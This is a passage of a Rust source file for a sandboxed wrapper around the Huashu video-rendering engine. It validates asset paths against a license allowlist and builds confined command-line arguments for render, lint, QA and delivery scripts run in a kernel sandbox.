                        || entry.layer.to_ascii_lowercase().contains(q)
                        || entry.family.as_str().to_ascii_lowercase().contains(q)
                }
            })
            .collect()
    }

    /// Lists all 8 real Canvas explainer grammars (`t1_3b1b`..`y5_kinetic_type`), optionally
    /// filtered by a case-insensitive substring match.
    pub fn list_canvas_grammars(&self, filter: Option<&str>) -> Vec<HuashuCanvasGrammar> {
        let needle = filter
            .map(|raw| raw.trim().to_ascii_lowercase())
            .filter(|s| !s.is_empty());

        CANVAS_GRAMMAR_SPECS
            .iter()
            .map(|&(id, name, category, script_rel, summary, best_for)| HuashuCanvasGrammar {
                id: id.to_owned(),
                name: name.to_owned(),
                category: category.to_owned(),
                script_rel: script_rel.to_owned(),
                summary: summary.to_owned(),
                best_for: best_for.to_owned(),
            })
            .filter(|grammar| match needle.as_deref() {
                None => true,
                Some(q) => {
                    grammar.id.to_ascii_lowercase().contains(q)
                        || grammar.name.to_ascii_lowercase().contains(q)
                        || grammar.category.to_ascii_lowercase().contains(q)
                        || grammar.summary.to_ascii_lowercase().contains(q)
                        || grammar.best_for.to_ascii_lowercase().contains(q)
                }
            })
            .collect()
    }

    /// Hard-blocks cloud scripts such as `scripts/koubo.py` unless `allow_cloud_opt_in` is true.
    pub fn guard_cloud_script(
        &self,
        script_name: &str,
        allow_cloud_opt_in: bool,
    ) -> Result<(), CodeFilmError> {
        validate_cloud_script_guard(script_name, allow_cloud_opt_in)
    }

    /// Enforces the MIT-safe asset policy and open-source font allowlist.
    ///
    /// Hard-blocks non-UTF-8 paths, whitespace-padded path components, path traversal (`..`),
    /// symlinks (including symlinked ancestor directories), remote URLs, bundled non-MIT character
    /// templates, demo exclusions (`clawd-*.gif`, `demos/_shared/hero/`,
    /// `demos/long_scroll/frames/`, `rig_huashu.js`, `strokes.js`), proprietary design files,
    /// and any font file whose stem is not on the explicit SIL OFL / Apache-2.0 / MIT allowlist.
    pub fn validate_asset_allowlist(&self, path: &Path) -> Result<(), CodeFilmError> {
        let Some(raw) = path.to_str() else {
            return Err(CodeFilmError::SandboxRejected(format!(
                "non-UTF-8 asset path rejected: {}",
                path.display()
            )));
        };
        let trimmed = raw.trim();
        if trimmed.is_empty() {
            return Err(CodeFilmError::SandboxRejected(
                "asset path must not be empty".to_owned(),
            ));
        }

        let normalized = trimmed.replace('\\', "/").to_ascii_lowercase();
        if has_url_scheme(&normalized) {
            return Err(CodeFilmError::UrlBlocked(trimmed.to_owned()));
        }

        if raw != trimmed {
            return Err(CodeFilmError::SandboxRejected(format!(
                "leading or trailing whitespace rejected in asset path: {}",
                path.display()
            )));
        }

        for comp in path.components() {
            match comp {
                Component::ParentDir => {
                    return Err(CodeFilmError::SandboxRejected(format!(
                        "path traversal rejected in asset path: {}",
                        path.display()
                    )));
                }
                Component::Normal(seg) => {
                    let Some(seg_str) = seg.to_str() else {
                        return Err(CodeFilmError::SandboxRejected(format!(
                            "non-UTF-8 path component rejected in asset path: {}",
                            path.display()
                        )));
                    };
                    if seg_str.is_empty() || seg_str != seg_str.trim() {
                        return Err(CodeFilmError::SandboxRejected(format!(
                            "whitespace-padded path component rejected in asset path: {}",
                            path.display()
                        )));
                    }
                }
                Component::RootDir | Component::CurDir | Component::Prefix(_) => {}
            }
        }

        reject_ancestor_symlinks(path)?;
        validate_asset_path_rules(path)?;

        if path.exists() {
            let canonical = std::fs::canonicalize(path)?;
            validate_asset_path_rules(&canonical)?;
        }

        Ok(())
    }

    /// Recursively walks `workdir` (skipping `node_modules`, `.git`, and `target`), refusing
    /// symlinks and validating every file and directory against `validate_asset_allowlist`.
    pub fn verify_workdir_assets(&self, workdir: &Path) -> Result<(), CodeFilmError> {
        let root_meta = std::fs::symlink_metadata(workdir)?;
        if root_meta.file_type().is_symlink() || !root_meta.is_dir() {
            return Err(CodeFilmError::SandboxRejected(format!(
                "huashu workdir must be a regular directory: {}",
                workdir.display()
            )));
        }
        self.verify_workdir_assets_rec(workdir)
    }

    fn verify_workdir_assets_rec(&self, dir: &Path) -> Result<(), CodeFilmError> {
        self.verify_workdir_assets_rec_inner(dir, false)
    }

    fn verify_workdir_assets_rec_inner(
        &self,
        dir: &Path,
        skip_unrelated_project_dirs: bool,
    ) -> Result<(), CodeFilmError> {
        for entry in std::fs::read_dir(dir)? {
            let entry = entry?;
            let entry_path = entry.path();
            let meta = std::fs::symlink_metadata(&entry_path)?;
            if meta.file_type().is_symlink() {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "symlink rejected inside huashu workdir: {}",
                    entry_path.display()
                )));
            }
            if meta.is_dir()
                && let Some(name) = entry.file_name().to_str()
                && (matches!(name, "node_modules" | ".git" | "target")
                    || (skip_unrelated_project_dirs
                        && UNRELATED_PROJECT_ROOT_DIRS.contains(&name)))
            {
                continue;
            }
            self.validate_asset_allowlist(&entry_path)?;
            if meta.is_dir() {
                self.verify_workdir_assets_rec_inner(&entry_path, false)?;
            } else if meta.is_file() {
                scan_huashu_source_content(&entry_path)?;
            }
        }
        Ok(())
    }

    /// Verifies MIT/OFL asset policy strictly scoped to the target shot/spec subdirectory
    /// (plus any declared local asset dependencies referenced by a target JSON spec), avoiding
    /// unrelated sibling folders under `work/` or `sandboxes/`.
    fn verify_target_assets(
        &self,
        project_root: &Path,
        workdir: &Path,
        target_rel: Option<&Path>,
    ) -> Result<(), CodeFilmError> {
        let scope = resolve_target_scope(project_root, workdir, target_rel)?;
        let root_meta = std::fs::symlink_metadata(&scope.scan_dir)?;
        if root_meta.file_type().is_symlink() || !root_meta.is_dir() {
            return Err(CodeFilmError::SandboxRejected(format!(
                "huashu workdir must be a regular directory: {}",
                scope.scan_dir.display()
            )));
        }
        if scope.is_project_root {
            self.verify_workdir_assets_rec_inner(&scope.scan_dir, true)?;
        } else {
            self.verify_workdir_assets_rec_inner(&scope.scan_dir, false)?;
        }
        if let Some(target_file) = scope.target_file.as_deref() {
            self.validate_asset_allowlist(target_file)?;
            scan_huashu_source_content(target_file)?;
            for dep in extract_declared_spec_dependencies(target_file, &scope.canon_project_root)? {
                self.verify_declared_spec_dep(&dep, &scope.canon_project_root)?;
            }
        }
        Ok(())
    }

    fn verify_declared_spec_dep(
        &self,
        dep: &Path,
        canon_project_root: &Path,
    ) -> Result<(), CodeFilmError> {
        self.validate_asset_allowlist(dep)?;
        let meta = match std::fs::symlink_metadata(dep) {
            Ok(meta) => meta,
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => return Ok(()),
            Err(err) => return Err(CodeFilmError::Io(err)),
        };
        if meta.file_type().is_symlink() {
            return Err(CodeFilmError::SandboxRejected(format!(
                "symlink rejected in declared spec dependency: {}",
                dep.display()
            )));
        }
        if meta.is_file() {
            scan_huashu_source_content(dep)?;
            scan_single_file_camel(dep, canon_project_root)?;
        } else if meta.is_dir() {
            self.verify_declared_spec_dep_dir_rec(dep, canon_project_root, 0)?;
        }
        Ok(())
    }

    fn verify_declared_spec_dep_dir_rec(
        &self,
        dir: &Path,
        canon_project_root: &Path,
        depth: usize,
    ) -> Result<(), CodeFilmError> {
        if depth > MAX_DEP_SCAN_DEPTH {
            return Err(CodeFilmError::SandboxRejected(format!(
                "declared spec dependency directory exceeds maximum scan depth ({MAX_DEP_SCAN_DEPTH}): {}",
                dir.display()
            )));
        }
        for entry in std::fs::read_dir(dir)? {
            let entry = entry?;
            let entry_path = entry.path();
            let meta = std::fs::symlink_metadata(&entry_path)?;
            if meta.file_type().is_symlink() {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "symlink rejected inside declared spec dependency directory: {}",
                    entry_path.display()
                )));
            }
            self.validate_asset_allowlist(&entry_path)?;
            if meta.is_dir() {
                self.verify_declared_spec_dep_dir_rec(&entry_path, canon_project_root, depth + 1)?;
            } else if meta.is_file() {
                scan_huashu_source_content(&entry_path)?;
                scan_single_file_camel(&entry_path, canon_project_root)?;
            }
        }
        Ok(())
    }

    fn render_script_path(&self) -> PathBuf {
        self.engine_root
            .join("scripts")
            .join("engine")
            .join("render.py")
    }

    fn script_path(&self, name: &str) -> PathBuf {
        self.engine_root.join("scripts").join(name)
    }

    /// Validates paths and recipe/style ID and constructs a clean argv list for
    /// `scripts/engine/render.py --spec <spec> --out <out_dir> --stills 0.5,2.0,4.0`.
    pub fn build_render_stills_args(
        &self,
        project_root: &Path,
        spec_rel: &Path,
        out_dir_rel: &Path,
        recipe_id: &str,
    ) -> Result<Vec<String>, CodeFilmError> {
        self.validate_style_or_recipe_id(recipe_id)?;
        let opts = HuashuRenderStillsOptions::default();
        self.build_render_stills_at_args(project_root, Some(spec_rel), out_dir_rel, &opts)
    }

    /// Builds argv for `scripts/engine/render.py` stills export with full configurable options.
    pub fn build_render_stills_at_args(
        &self,
        project_root: &Path,
        spec_rel: Option<&Path>,
        out_dir_rel: &Path,
        opts: &HuashuRenderStillsOptions,
    ) -> Result<Vec<String>, CodeFilmError> {
        let stills_csv = validate_csv_timestamps(&opts.stills_csv)?;
        let out_dir_path = confine_project_path(project_root, out_dir_rel)?;
        let script = self.render_script_path();

        let mut args = vec![script.to_string_lossy().into_owned()];
        if let Some(spec) = spec_rel {
            let spec_path = confine_project_path(project_root, spec)?;
            args.push("--spec".to_owned());
            args.push(spec_path.to_string_lossy().into_owned());
        }
        args.push("--out".to_owned());
        args.push(out_dir_path.to_string_lossy().into_owned());
        args.push("--stills".to_owned());
        args.push(stills_csv);

        if let Some(fps) = opts.fps {
            args.push("--fps".to_owned());
            args.push(fps.to_string());
        }
        if let Some(width) = opts.width {
            args.push("--width".to_owned());
            args.push(width.to_string());
        }
        if let Some(height) = opts.height {
            args.push("--height".to_owned());
            args.push(height.to_string());
        }
        if let Some(solo) = opts.solo.as_deref() {
            validate_safe_token(solo, "solo")?;
            args.push("--solo".to_owned());
            args.push(solo.to_owned());
        }
        if let Some(film) = opts.film.as_deref() {
            validate_safe_token(film, "film")?;
            args.push("--film".to_owned());
            args.push(film.to_owned());
        }
        if opts.no_counter {
            args.push("--no-counter".to_owned());
        }

        Ok(args)
    }

    /// Validates paths, recipe/style ID, optional grammar ID, and `.mp4` output extension, then
    /// constructs a clean argv list for `scripts/engine/render.py --spec <spec> --out <out_mp4>`.
    pub fn build_render_spec_args(
        &self,
        project_root: &Path,
        spec_rel: &Path,
        output_mp4_rel: &Path,
        recipe_id: &str,
        grammar_id: Option<&str>,
    ) -> Result<Vec<String>, CodeFilmError> {
        self.validate_style_or_recipe_id(recipe_id)?;
        if let Some(grammar) = grammar_id {
            validate_grammar_id(grammar)?;
        }
        let opts = HuashuRenderSpecOptions::default();
        self.build_render_spec_options_args(project_root, Some(spec_rel), output_mp4_rel, &opts)
    }

    /// Builds argv for `scripts/engine/render.py` full video or parametric clip rendering.
    pub fn build_render_spec_options_args(
        &self,
        project_root: &Path,
        spec_rel: Option<&Path>,
        out_video_rel: &Path,
        opts: &HuashuRenderSpecOptions,
    ) -> Result<Vec<String>, CodeFilmError> {
        let ext_ok = out_video_rel.extension().is_some_and(|ext| {
            ext.eq_ignore_ascii_case("mp4") || (opts.alpha && ext.eq_ignore_ascii_case("mov"))
        });
        if !ext_ok {
            let expected = if opts.alpha { ".mp4 or .mov" } else { ".mp4" };
            return Err(CodeFilmError::SandboxRejected(format!(
                "render spec output must end with {expected}: {}",
                out_video_rel.display()
            )));
        }

        let out_video_path = confine_project_path(project_root, out_video_rel)?;
        let script = self.render_script_path();
        let mut args = vec![script.to_string_lossy().into_owned()];

        if let Some(spec) = spec_rel {
            let spec_path = confine_project_path(project_root, spec)?;
            args.push("--spec".to_owned());
            args.push(spec_path.to_string_lossy().into_owned());
        }
        args.push("--out".to_owned());
        args.push(out_video_path.to_string_lossy().into_owned());

        if opts.alpha {
            args.push("--alpha".to_owned());
        }
        if let Some(fps) = opts.fps {
            args.push("--fps".to_owned());
            args.push(fps.to_string());
        }
        if let Some(width) = opts.width {
            args.push("--width".to_owned());
            args.push(width.to_string());
        }
        if let Some(height) = opts.height {
            args.push("--height".to_owned());
            args.push(height.to_string());
        }
        if let Some(audio) = opts.audio_rel.as_deref() {
            let audio_path = confine_project_path(project_root, audio)?;
            self.validate_asset_allowlist(&audio_path)?;
            args.push("--audio".to_owned());
            args.push(audio_path.to_string_lossy().into_owned());
        }
        if let Some(crf) = opts.crf {
            args.push("--crf".to_owned());
            args.push(crf.to_string());
        }
        if let Some(from_sec) = opts.from_sec {
            validate_non_negative_finite_f64(from_sec, "from_sec")?;
            args.push("--from".to_owned());
            args.push(format!("{from_sec}"));
        }
        if let Some(to_sec) = opts.to_sec {
            validate_non_negative_finite_f64(to_sec, "to_sec")?;
            args.push("--to".to_owned());
            args.push(format!("{to_sec}"));
        }
        if let Some(film) = opts.film.as_deref() {
            validate_safe_token(film, "film")?;
            args.push("--film".to_owned());
            args.push(film.to_owned());
        }
        if let Some(solo) = opts.solo.as_deref() {
            validate_safe_token(solo, "solo")?;
            args.push("--solo".to_owned());
            args.push(solo.to_owned());
        }

        Ok(args)
    }

    /// Builds argv for layout audit via `scripts/engine/render.py --spec <spec> --audit [json]`.
    pub fn build_audit_spec_args(
        &self,
        project_root: &Path,
        spec_rel: &Path,
        audit_json_rel: Option<&Path>,
    ) -> Result<Vec<String>, CodeFilmError> {
        let spec_path = confine_project_path(project_root, spec_rel)?;
        let script = self.render_script_path();
        let mut args = vec![
            script.to_string_lossy().into_owned(),
            "--spec".to_owned(),
            spec_path.to_string_lossy().into_owned(),
            "--audit".to_owned(),
        ];
        if let Some(audit_rel) = audit_json_rel {
            let audit_path = confine_project_path(project_root, audit_rel)?;
            args.push(audit_path.to_string_lossy().into_owned());
        }
        Ok(args)
    }

    /// Builds a kernel-sandboxed `Command` wrapping the Huashu Python runtime with read-only binds
    /// for the engine root, venv directory, and `Playwright` `Chromium` cache when present, plus
    /// Linux `SwiftShader` software rendering (`LIBGL_ALWAYS_SOFTWARE=1`).
    pub fn build_sandboxed_command(
        &self,
        workdir: &Path,
        project_root: &Path,
        args: &[String],
    ) -> Result<Command, CodeFilmError> {
        let mut extra_ro_binds = Vec::new();
        for dir in [&self.engine_root, &self.venv_dir] {
            if dir.exists() {
                extra_ro_binds.push(dir.clone());
            }
        }

        let chromium_cache = if self.chromium_cache_dir.exists() {
            let cache_dir = std::fs::canonicalize(&self.chromium_cache_dir)?;
            let Some(cache_str) = cache_dir.to_str() else {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "non-UTF-8 chromium cache path rejected: {}",
                    cache_dir.display()
                )));
            };
            if cache_str.contains(['=', '\0', '\n', '\r']) {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "disallowed character in chromium cache path: {}",
                    cache_dir.display()
                )));
            }
            extra_ro_binds.push(cache_dir.clone());
            Some(cache_dir)
        } else {
            None
        };

        let py_path = require_venv_python(&self.venv_dir, "huashu-art-motion")?;
        for py_prefix in collect_python_toolchain_ro_binds(&self.venv_dir, &py_path) {
            if should_push_ro_bind(&extra_ro_binds, &py_prefix) {
                extra_ro_binds.push(py_prefix);
            }
        }
        let program = py_path.to_string_lossy().into_owned();

        let mut cmd = sandboxed_command("/usr/bin/env", workdir, project_root, &extra_ro_binds)?;
        cmd.arg("LIBGL_ALWAYS_SOFTWARE=1");
        if let Some(cache_dir) = chromium_cache {
            cmd.arg(format!("PLAYWRIGHT_BROWSERS_PATH={}", cache_dir.display()));
        }
        cmd.arg(&program);
        cmd.args(args);
        Ok(cmd)
    }

    /// Scans the target shot/spec subdirectory with `scan_untrusted_source_tree`, validates scoped
    /// assets against the MIT/OFL allowlist, builds confined render-stills args, and runs the
    /// render inside the kernel sandbox with a bounded execution timeout.
    pub fn execute_render_stills(
        &self,
        project_root: &Path,
        workdir: &Path,
        spec_rel: &Path,
        out_dir_rel: &Path,
        recipe_id: &str,
    ) -> Result<String, CodeFilmError> {
        verify_workdir_clean(project_root, workdir, Some(spec_rel))?;
        self.verify_target_assets(project_root, workdir, Some(spec_rel))?;
        let args = self.build_render_stills_args(project_root, spec_rel, out_dir_rel, recipe_id)?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_render(&mut cmd, DEFAULT_RENDER_TIMEOUT)
    }

    /// Renders preview stills at explicit timestamps via `scripts/engine/render.py --stills`.
    pub fn render_stills_at(
        &self,
        project_root: &Path,
        workdir: &Path,
        spec_rel: Option<&Path>,
        out_dir_rel: &Path,
        opts: &HuashuRenderStillsOptions,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        verify_workdir_clean(project_root, workdir, spec_rel)?;
        self.verify_target_assets(project_root, workdir, spec_rel)?;
        let args = self.build_render_stills_at_args(project_root, spec_rel, out_dir_rel, opts)?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_RENDER_TIMEOUT, "huashu-art render stills")
    }

    /// Scans the target shot/spec subdirectory with `scan_untrusted_source_tree`, validates scoped
    /// assets against the MIT/OFL allowlist, builds confined render-spec args, and runs the render
    /// inside the kernel sandbox with a bounded execution timeout.
    pub fn execute_render_spec(
        &self,
        project_root: &Path,
        workdir: &Path,
        spec_rel: &Path,
        output_mp4_rel: &Path,
        recipe_id: &str,
        grammar_id: Option<&str>,
    ) -> Result<String, CodeFilmError> {
        verify_workdir_clean(project_root, workdir, Some(spec_rel))?;
        self.verify_target_assets(project_root, workdir, Some(spec_rel))?;
        let args = self.build_render_spec_args(
            project_root,
            spec_rel,
            output_mp4_rel,
            recipe_id,
            grammar_id,
        )?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_render(&mut cmd, DEFAULT_RENDER_TIMEOUT)
    }

    /// Renders a parametric clip or full film via `scripts/engine/render.py` with full options.
    pub fn render_spec_with_options(
        &self,
        project_root: &Path,
        workdir: &Path,
        spec_rel: Option<&Path>,
        out_video_rel: &Path,
        opts: &HuashuRenderSpecOptions,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        verify_workdir_clean(project_root, workdir, spec_rel)?;
        self.verify_target_assets(project_root, workdir, spec_rel)?;
        if let Some(audio) = opts.audio_rel.as_deref() {
            let audio_path = confine_project_path(project_root, audio)?;
            self.validate_asset_allowlist(&audio_path)?;
        }
        let args =
            self.build_render_spec_options_args(project_root, spec_rel, out_video_rel, opts)?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_RENDER_TIMEOUT, "huashu-art render spec")
    }

    /// Runs the `scripts/engine/render.py --spec <spec> --audit` layout audit.
    pub fn audit_spec(
        &self,
        project_root: &Path,
        workdir: &Path,
        spec_rel: &Path,
        audit_json_rel: Option<&Path>,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        verify_workdir_clean(project_root, workdir, Some(spec_rel))?;
        self.verify_target_assets(project_root, workdir, Some(spec_rel))?;
        let args = self.build_audit_spec_args(project_root, spec_rel, audit_json_rel)?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_QA_TIMEOUT, "huashu-art audit")
    }

    /// Builds argv for `scripts/storyboard_lint.py <md> [--script <txt>]`.
    pub fn build_storyboard_lint_args(
        &self,
        project_root: &Path,
        storyboard_md_rel: &Path,
        narration_script_rel: Option<&Path>,
    ) -> Result<Vec<String>, CodeFilmError> {
        let md_path = confine_project_path(project_root, storyboard_md_rel)?;
        let mut args = vec![
            self.script_path("storyboard_lint.py")
                .to_string_lossy()
                .into_owned(),
            md_path.to_string_lossy().into_owned(),
        ];
        if let Some(script_rel) = narration_script_rel {
            let script_path = confine_project_path(project_root, script_rel)?;
            args.push("--script".to_owned());
            args.push(script_path.to_string_lossy().into_owned());
        }
        Ok(args)
    }

    /// Runs `scripts/storyboard_lint.py` inside the kernel sandbox.
    pub fn storyboard_lint(
        &self,
        project_root: &Path,
        workdir: &Path,
        storyboard_md_rel: &Path,
        narration_script_rel: Option<&Path>,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        self.verify_target_assets(project_root, workdir, Some(storyboard_md_rel))?;
        if let Some(script_rel) = narration_script_rel {
            let script_path = confine_project_path(project_root, script_rel)?;
            self.validate_asset_allowlist(&script_path)?;
        }
        let args = self.build_storyboard_lint_args(
            project_root,
            storyboard_md_rel,
            narration_script_rel,
        )?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_QA_TIMEOUT, "huashu-art storyboard_lint")
    }

    /// Builds argv for `scripts/clip_lint.py <spec.json> [--strict]`.
    pub fn build_clip_lint_args(
        &self,
        project_root: &Path,
        spec_json_rel: &Path,
        strict: bool,
    ) -> Result<Vec<String>, CodeFilmError> {
        let spec_path = confine_project_path(project_root, spec_json_rel)?;
        let mut args = vec![
            self.script_path("clip_lint.py")
                .to_string_lossy()
                .into_owned(),
            spec_path.to_string_lossy().into_owned(),
        ];
        if strict {
            args.push("--strict".to_owned());
        }
        Ok(args)
    }

    /// Runs `scripts/clip_lint.py` inside the kernel sandbox.
    pub fn clip_lint(
        &self,
        project_root: &Path,
        workdir: &Path,
        spec_json_rel: &Path,
        strict: bool,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        self.verify_target_assets(project_root, workdir, Some(spec_json_rel))?;
        let args = self.build_clip_lint_args(project_root, spec_json_rel, strict)?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_QA_TIMEOUT, "huashu-art clip_lint")
    }

    /// Builds argv for `scripts/concat_shots.py <inputs...> --out <mp4> [--audio] [--fps] [--crf] [--dry-run]`.
    #[allow(clippy::too_many_arguments)]
    pub fn build_concat_shots_args(
        &self,
        project_root: &Path,
        inputs_rel: &[PathBuf],
        out_mp4_rel: &Path,
        audio_rel: Option<&Path>,
        fps: Option<u32>,
        crf: Option<u32>,
        dry_run: bool,
    ) -> Result<Vec<String>, CodeFilmError> {
        if inputs_rel.is_empty() {
            return Err(CodeFilmError::SandboxRejected(
                "concat_shots requires at least one input shot or directory".to_owned(),
            ));
        }
        let out_path = confine_project_path(project_root, out_mp4_rel)?;
        let mut args = vec![self
            .script_path("concat_shots.py")
            .to_string_lossy()
            .into_owned()];
        for input in inputs_rel {
            let confined = confine_project_path(project_root, input)?;
            args.push(confined.to_string_lossy().into_owned());
        }
        args.push("--out".to_owned());
        args.push(out_path.to_string_lossy().into_owned());
        if let Some(audio) = audio_rel {
            let audio_path = confine_project_path(project_root, audio)?;
            args.push("--audio".to_owned());
            args.push(audio_path.to_string_lossy().into_owned());
        }
        if let Some(f) = fps {
            args.push("--fps".to_owned());
            args.push(f.to_string());
        }
        if let Some(c) = crf {
            args.push("--crf".to_owned());
            args.push(c.to_string());
        }
        if dry_run {
            args.push("--dry-run".to_owned());
        }
        Ok(args)
    }

    /// Runs `scripts/concat_shots.py` inside the kernel sandbox.
    #[allow(clippy::too_many_arguments)]
    pub fn concat_shots(
        &self,
        project_root: &Path,
        workdir: &Path,
        inputs_rel: &[PathBuf],
        out_mp4_rel: &Path,
        audio_rel: Option<&Path>,
        fps: Option<u32>,
        crf: Option<u32>,
        dry_run: bool,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        let args = self.build_concat_shots_args(
            project_root,
            inputs_rel,
            out_mp4_rel,
            audio_rel,
            fps,
            crf,
            dry_run,
        )?;
        for input in inputs_rel {
            self.verify_target_assets(project_root, workdir, Some(input.as_path()))?;
        }
        if let Some(audio) = audio_rel {
            let audio_path = confine_project_path(project_root, audio)?;
            self.validate_asset_allowlist(&audio_path)?;
        }
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_EXECUTION_TIMEOUT, "huashu-art concat_shots")
    }

    /// Builds argv for `scripts/qa.py --spec <json>|--project <dir> [--out <dir>] [--fps F]`.
    pub fn build_qa_args(
        &self,
        project_root: &Path,
        spec_rel: Option<&Path>,
        project_dir_rel: Option<&Path>,
        out_dir_rel: Option<&Path>,
        fps: Option<f64>,
    ) -> Result<Vec<String>, CodeFilmError> {
        if spec_rel.is_none() && project_dir_rel.is_none() {
            return Err(CodeFilmError::SandboxRejected(
                "qa requires either spec_rel or project_dir_rel".to_owned(),
            ));
        }
        let mut args = vec![self.script_path("qa.py").to_string_lossy().into_owned()];
        if let Some(spec) = spec_rel {
            let p = confine_project_path(project_root, spec)?;
            args.push("--spec".to_owned());
            args.push(p.to_string_lossy().into_owned());
        }
        if let Some(proj) = project_dir_rel {
            let p = confine_project_path(project_root, proj)?;
            args.push("--project".to_owned());
            args.push(p.to_string_lossy().into_owned());
        }
        if let Some(out) = out_dir_rel {
            let p = confine_project_path(project_root, out)?;
            args.push("--out".to_owned());
            args.push(p.to_string_lossy().into_owned());
        }
        if let Some(f) = fps {
            validate_non_negative_finite_f64(f, "fps")?;
            args.push("--fps".to_owned());
            args.push(format!("{f}"));
        }
        Ok(args)
    }

    /// Runs `scripts/qa.py` inside the kernel sandbox.
    pub fn qa(
        &self,
        project_root: &Path,
        workdir: &Path,
        spec_rel: Option<&Path>,
        project_dir_rel: Option<&Path>,
        out_dir_rel: Option<&Path>,
        fps: Option<f64>,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        let args = self.build_qa_args(project_root, spec_rel, project_dir_rel, out_dir_rel, fps)?;
        for target in [spec_rel, project_dir_rel].into_iter().flatten() {
            verify_workdir_clean(project_root, workdir, Some(target))?;
            self.verify_target_assets(project_root, workdir, Some(target))?;
        }
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_EXECUTION_TIMEOUT, "huashu-art qa")
    }

    /// Builds argv for `scripts/subzone_gate.py <video> [--band N] [--fps F] [--thresh N]`.
    pub fn build_subzone_gate_args(
        &self,
        project_root: &Path,
        video_rel: &Path,
        band: Option<u32>,
        fps: Option<f64>,
        thresh: Option<u32>,
    ) -> Result<Vec<String>, CodeFilmError> {
        let video_path = confine_project_path(project_root, video_rel)?;
        let mut args = vec![
            self.script_path("subzone_gate.py")
                .to_string_lossy()
                .into_owned(),
            video_path.to_string_lossy().into_owned(),
        ];
        if let Some(b) = band {
            args.push("--band".to_owned());
            args.push(b.to_string());
        }
        if let Some(f) = fps {
            validate_non_negative_finite_f64(f, "fps")?;
            args.push("--fps".to_owned());
            args.push(format!("{f}"));
        }
        if let Some(t) = thresh {
            args.push("--thresh".to_owned());
            args.push(t.to_string());
        }
        Ok(args)
    }

    /// Runs `scripts/subzone_gate.py` inside the kernel sandbox.
    pub fn subzone_gate(
        &self,
        project_root: &Path,
        workdir: &Path,
        video_rel: &Path,
        band: Option<u32>,
        fps: Option<f64>,
        thresh: Option<u32>,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        self.verify_target_assets(project_root, workdir, Some(video_rel))?;
        let args = self.build_subzone_gate_args(project_root, video_rel, band, fps, thresh)?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_QA_TIMEOUT, "huashu-art subzone_gate")
    }

    /// Builds argv for `scripts/film_gate.py <mp4> --json [--vertical auto|yes|no] [--sub-band F] [--no-template]`.
    pub fn build_film_gate_args(
        &self,
        project_root: &Path,
        mp4_rel: &Path,
        vertical: Option<&str>,
        sub_band: Option<f64>,
        no_template: bool,
    ) -> Result<Vec<String>, CodeFilmError> {
        let mp4_path = confine_project_path(project_root, mp4_rel)?;
        let mut args = vec![
            self.script_path("film_gate.py")
                .to_string_lossy()
                .into_owned(),
            mp4_path.to_string_lossy().into_owned(),
            "--json".to_owned(),
        ];
        if let Some(v) = vertical {
            if !matches!(v, "auto" | "yes" | "no") {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "invalid film_gate --vertical value (expected auto|yes|no): {v}"
                )));
            }
            args.push("--vertical".to_owned());
            args.push(v.to_owned());
        }
        if let Some(sb) = sub_band {
            validate_non_negative_finite_f64(sb, "sub_band")?;
            args.push("--sub-band".to_owned());
            args.push(format!("{sb}"));
        }
        if no_template {
            args.push("--no-template".to_owned());
        }
        Ok(args)
    }

    /// Runs `scripts/film_gate.py --json` inside the kernel sandbox.
    pub fn film_gate(
        &self,
        project_root: &Path,
        workdir: &Path,
        mp4_rel: &Path,
        vertical: Option<&str>,
        sub_band: Option<f64>,
        no_template: bool,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        self.verify_target_assets(project_root, workdir, Some(mp4_rel))?;
        let args = self.build_film_gate_args(project_root, mp4_rel, vertical, sub_band, no_template)?;
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_EXECUTION_TIMEOUT, "huashu-art film_gate")
    }

    /// Builds argv for `scripts/deliver.py`.
    #[allow(clippy::too_many_arguments)]
    pub fn build_deliver_args(
        &self,
        project_root: &Path,
        mp4_rel: Option<&Path>,
        out_dir_rel: Option<&Path>,
        spec_rel: Option<&Path>,
        project_dir_rel: Option<&Path>,
        qa_dir_rel: Option<&Path>,
        verify_notes_rel: Option<&Path>,
    ) -> Result<Vec<String>, CodeFilmError> {
        if verify_notes_rel.is_none() && mp4_rel.is_none() {
            return Err(CodeFilmError::SandboxRejected(
                "deliver requires either mp4_rel or verify_notes_rel".to_owned(),
            ));
        }
        let mut args = vec![self
            .script_path("deliver.py")
            .to_string_lossy()
            .into_owned()];
        if let Some(verify) = verify_notes_rel {
            let p = confine_project_path(project_root, verify)?;
            args.push("--verify".to_owned());
            args.push(p.to_string_lossy().into_owned());
            return Ok(args);
        }
        if let Some(mp4) = mp4_rel {
            let p = confine_project_path(project_root, mp4)?;
            args.push(p.to_string_lossy().into_owned());
        }
        if let Some(out) = out_dir_rel {
            let p = confine_project_path(project_root, out)?;
